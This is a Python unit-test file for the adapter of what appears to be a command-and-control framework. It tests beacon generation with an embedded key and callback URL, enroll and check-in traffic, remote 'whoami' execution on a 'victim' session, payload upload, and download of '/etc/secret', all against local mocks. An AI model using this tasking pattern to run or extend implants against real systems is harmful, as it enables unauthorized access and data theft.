import base64
import http.server
import json
import os
import subprocess
import sys
import tempfile
import threading
import time
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

from c2.adapters.native import NativeAdapter


class NativeAdapterTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = self.tmp.name
        os.makedirs(os.path.join(self.dir, "tasks"))
        os.makedirs(os.path.join(self.dir, "results"))
        self.state = {
            "profiles": {
                "p_1": {
                    "id": "p_1", "name": "default", "protocol": "http", "host": "127.0.0.1",
                    "port": 8787, "beacon_key": "bk_test", "sleep": 2, "jitter": 5,
                }
            },
            "sessions": {
                "s_1": {
                    "id": "s_1", "profile_id": "p_1", "status": "active", "hostname": "victim",
                    "username": "alice", "os": "linux", "arch": "x64", "token_hash": "secret",
                }
            },
            "tasks": {},
        }
        self._write_state()
        self.adapter = NativeAdapter("native", {"state_dir": self.dir, "timeout_seconds": 3})

    def tearDown(self):
        self.tmp.cleanup()

    def _write_state(self):
        with open(os.path.join(self.dir, "state.json"), "w", encoding="utf-8") as fh:
            json.dump(self.state, fh)

    def _complete_task_in_background(self, session_id, responder):
        tasks_dir = os.path.join(self.dir, "tasks")
        results_dir = os.path.join(self.dir, "results")

        def worker():
            deadline = time.time() + 3
            while time.time() < deadline:
                names = [n for n in os.listdir(tasks_dir) if n.endswith(".json")]
                if names:
                    with open(os.path.join(tasks_dir, names[0]), encoding="utf-8") as fh:
                        task = json.load(fh)
                    res = responder(task)
                    tmp = os.path.join(results_dir, "." + task["id"] + ".tmp")
                    with open(tmp, "w", encoding="utf-8") as fh:
                        json.dump(res, fh)
                    os.replace(tmp, os.path.join(results_dir, task["id"] + ".json"))
                    return
                time.sleep(0.02)

        th = threading.Thread(target=worker)
        th.start()
        return th

    def test_generate_embeds_profile_and_compiles(self):
        out = self.adapter.generate(protocol="http", host="10.0.0.1", port=8080, save="")
        self.assertIn("artex_beacon.py", out["filename"])
        self.assertIn("bk_test", out["content"])
        self.assertIn("http://10.0.0.1:8080", out["content"])
        self.assertIn('API_PREFIX = "/api/neuroartex/beacon"', out["content"])
        compile(out["content"], "artex_beacon.py", "exec")
        self.assertEqual(out["port"], 8080)


    def test_generated_beacon_hits_public_api_paths(self):
        paths = []
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length) if length else b""
                paths.append((self.path, self.headers.get("Authorization", "")))
                if self.path == "/api/neuroartex/beacon/enroll":
                    payload = {
                        "ok": True, "session_id": "s_1", "session_token": "tok_1",
                        "profile_id": "p_1", "sleep": 2, "jitter": 0,
                    }
                elif self.path == "/api/neuroartex/beacon/s_1/checkin":
                    outer.assertEqual(self.headers.get("Authorization"), "Bearer tok_1")
                    payload = {"ok": True, "tasks": [], "sleep": 2, "jitter": 0}
                else:
                    self.send_response(404)
                    self.end_headers()
                    return
                raw = json.dumps(payload).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

            def log_message(self, *args):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        th = threading.Thread(target=server.serve_forever, daemon=True)
        th.start()
        try:
            generated = self.adapter.generate(protocol="http", host="127.0.0.1", port=port)
            script = os.path.join(self.dir, "beacon.py")
            with open(script, "w", encoding="utf-8") as fh:
                fh.write(generated["content"])
            proc = subprocess.run([sys.executable, script, "--once"], capture_output=True, timeout=10)
            self.assertEqual(proc.returncode, 0, proc.stderr.decode())
        finally:
            server.shutdown()
            server.server_close()
        self.assertEqual(paths[0][0], "/api/neuroartex/beacon/enroll")
        self.assertEqual(paths[0][1], "Bearer bk_test")
        self.assertEqual(paths[1][0], "/api/neuroartex/beacon/s_1/checkin")

    def test_execute_waits_for_real_result(self):
        th = self._complete_task_in_background(
            "s_1",
            lambda task: {
                "task_id": task["id"], "session_id": "s_1", "ok": True,
                "output": "alice\n", "exit_code": 0, "completed_at": int(time.time()),
            },
        )
        out = self.adapter.execute("s_1", "whoami")
        th.join(timeout=2)
        self.assertEqual(out["output"], "alice\n")
        self.assertEqual(out["exit_code"], 0)
        self.assertTrue(out["task_id"].startswith("t_"))

    def test_upload_sends_base64_content(self):
        local = os.path.join(self.dir, "payload.bin")
        with open(local, "wb") as fh:
            fh.write(b"hello-beacon")
        seen = {}

        def responder(task):
            seen.update(task)
            return {"task_id": task["id"], "ok": True, "output": "uploaded", "completed_at": int(time.time())}

        th = self._complete_task_in_background("s_1", responder)
        out = self.adapter.upload("s_1", local, "/tmp/payload.bin")
        th.join(timeout=2)
        self.assertEqual(seen["kind"], "upload")
        self.assertEqual(seen["remote"], "/tmp/payload.bin")
        self.assertEqual(base64.b64decode(seen["content_b64"]), b"hello-beacon")
        self.assertEqual(out["status"], "completed")

    def test_download_writes_local_file(self):
        payload = b"secret-file"
        th = self._complete_task_in_background(
            "s_1",
            lambda task: {
                "task_id": task["id"], "ok": True, "output": "downloaded",
                "content_b64": base64.b64encode(payload).decode("ascii"), "completed_at": int(time.time()),
            },
        )
        local = os.path.join(self.dir, "out", "downloaded.bin")
        out = self.adapter.download("s_1", "/etc/secret", local)
        th.join(timeout=2)
        with open(local, "rb") as fh:
            self.assertEqual(fh.read(), payload)
        self.assertEqual(out["bytes"], len(payload))

    def test_timeout_is_error_not_fake_success(self):
        adapter = NativeAdapter("native", {"state_dir": self.dir, "timeout_seconds": 1})
        with self.assertRaises(Exception):
            adapter.execute("s_1", "whoami")

    def test_status_and_sessions_hide_token_hash(self):
        sessions = self.adapter.sessions()["sessions"]
        self.assertEqual(len(sessions), 1)
        self.assertNotIn("token_hash", sessions[0])
        self.assertEqual(self.adapter.status()["sessions_active"], 1)


if __name__ == "__main__":
    unittest.main()
